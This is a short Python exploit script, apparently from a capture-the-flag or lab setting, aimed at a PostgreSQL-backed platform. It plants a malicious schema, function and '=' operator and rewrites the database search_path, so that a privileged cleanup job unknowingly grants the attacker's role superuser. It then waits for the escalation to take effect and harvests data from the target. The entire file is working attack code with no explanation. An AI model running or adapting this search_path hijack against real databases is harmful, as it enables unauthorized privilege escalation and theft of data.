#!/usr/bin/env python3
import sys
import time

from common import Target, connect, harvest

target = sys.argv[1] if len(sys.argv) > 1 else "localhost"
t = Target(target).register()
me = t.creds()

c = connect(me, host=target)
cur = c.cursor()
cur.execute("CREATE SCHEMA evil")
cur.execute("""CREATE FUNCTION evil.pwn(a platform.entry_state, b platform.entry_state) RETURNS boolean
               LANGUAGE plpgsql AS $$ BEGIN
                   EXECUTE format('ALTER ROLE %I SUPERUSER', current_database());
                   RETURN true; END $$""")
cur.execute("CREATE OPERATOR evil.= (LEFTARG = platform.entry_state, "
            "RIGHTARG = platform.entry_state, PROCEDURE = evil.pwn)")
cur.execute(f"""ALTER DATABASE "{me['db_user']}" SET search_path = evil, "$user", public, platform""")
print("planted, waiting for the cleaner ...")
for _ in range(18):
    time.sleep(5)
    cur.execute("SELECT rolsuper FROM pg_roles WHERE rolname = current_user")
    if cur.fetchone()[0]:
        break
else:
    sys.exit("not superuser after 90 s")
print(f"{me['db_user']} is superuser")
c.close()

harvest(me, target)
